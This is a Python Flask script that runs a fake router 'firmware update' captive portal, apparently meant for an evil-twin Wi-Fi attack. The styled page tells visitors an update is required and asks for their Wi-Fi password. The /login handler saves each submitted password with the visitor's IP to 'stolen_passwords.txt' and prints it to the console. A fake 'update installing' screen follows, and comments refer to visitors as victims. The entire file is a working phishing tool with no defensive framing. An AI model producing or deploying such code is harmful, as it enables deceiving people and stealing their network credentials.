from flask import Flask, render_template_string, request, redirect

app = Flask(__name__)

# This is the "Premium" looking router update page
HTML_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <title>Router Firmware Update</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <style>
        body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; background: #eaeff2; text-align: center; padding-top: 50px; margin: 0; }
        .box { background: white; width: 90%; max-width: 400px; margin: 0 auto; padding: 30px; border-radius: 12px; box-shadow: 0 10px 25px rgba(0,0,0,0.1); border-top: 5px solid #0056b3; }
        h1 { color: #333; font-size: 22px; margin-bottom: 20px; }
        p { color: #666; line-height: 1.5; font-size: 14px; }
        .warning-icon { font-size: 50px; margin-bottom: 10px; display: block; }
        input { width: 100%; padding: 12px; margin: 20px 0; border: 1px solid #ddd; border-radius: 6px; box-sizing: border-box; font-size: 16px; }
        button { background: #007bff; color: white; border: none; padding: 14px 25px; border-radius: 6px; cursor: pointer; font-size: 16px; font-weight: bold; width: 100%; transition: background 0.2s; }
        button:hover { background: #0056b3; }
        .footer { margin-top: 20px; font-size: 12px; color: #999; }
    </style>
</head>
<body>
    <div class="box">
        <span class="warning-icon">⚙️</span>
        <h1>Firmware Update Required</h1>
        <p>Your router requires a critical security update to restore internet connectivity for <b>{{ essid }}</b>.</p>
        <p>Please enter your Wi-Fi password to authenticate and begin the automated update process.</p>
        <form method="POST" action="/login">
            <input type="password" name="password" placeholder="Wi-Fi Password" required autofocus>
            <button type="submit">Verify & Install Update</button>
        </form>
        <div class="footer">
            &copy; Router Administration Panel v4.2.1
        </div>
    </div>
</body>
</html>
"""

@app.route('/')
def home():
    # Attempt to get ESSID from the request or use a default
    essid = request.args.get('essid', 'Local Network')
    return render_template_string(HTML_PAGE, essid=essid)

@app.route('/login', methods=['POST'])
def login():
    password = request.form.get('password')
    # Save the captured password
    with open("stolen_passwords.txt", "a") as f:
        f.write(f"[{request.remote_addr}] CAPTURED PASSWORD: {password}\n")
    
    print(f"\n\n\033[92m[!!!] GOT IT FROM {request.remote_addr}: {password}\033[0m\n\n")
    return """
    <div style="font-family: sans-serif; text-align: center; padding-top: 100px;">
        <h1 style="color: #28a745;">Authentication Successful</h1>
        <p>The update is now installing. Your router will reboot automatically in 2-3 minutes.</p>
        <p>Please do not close this window.</p>
        <div style="width: 50px; height: 50px; border: 5px solid #f3f3f3; border-top: 5px solid #28a745; border-radius: 50%; animation: spin 1s linear infinite; margin: 20px auto;"></div>
        <style>@keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }</style>
    </div>
    """

# Catch-all for Captive Portal (Redirects any 404/other paths to home)
@app.errorhandler(404)
def page_not_found(e):
    return redirect('/')

if __name__ == '__main__':
    # Bind to 0.0.0.0 to ensure it doesn't crash if 10.0.0.1 isn't ready yet.
    # The iptables rules will still ensure only victims see this page.
    app.run(host='0.0.0.0', port=80)
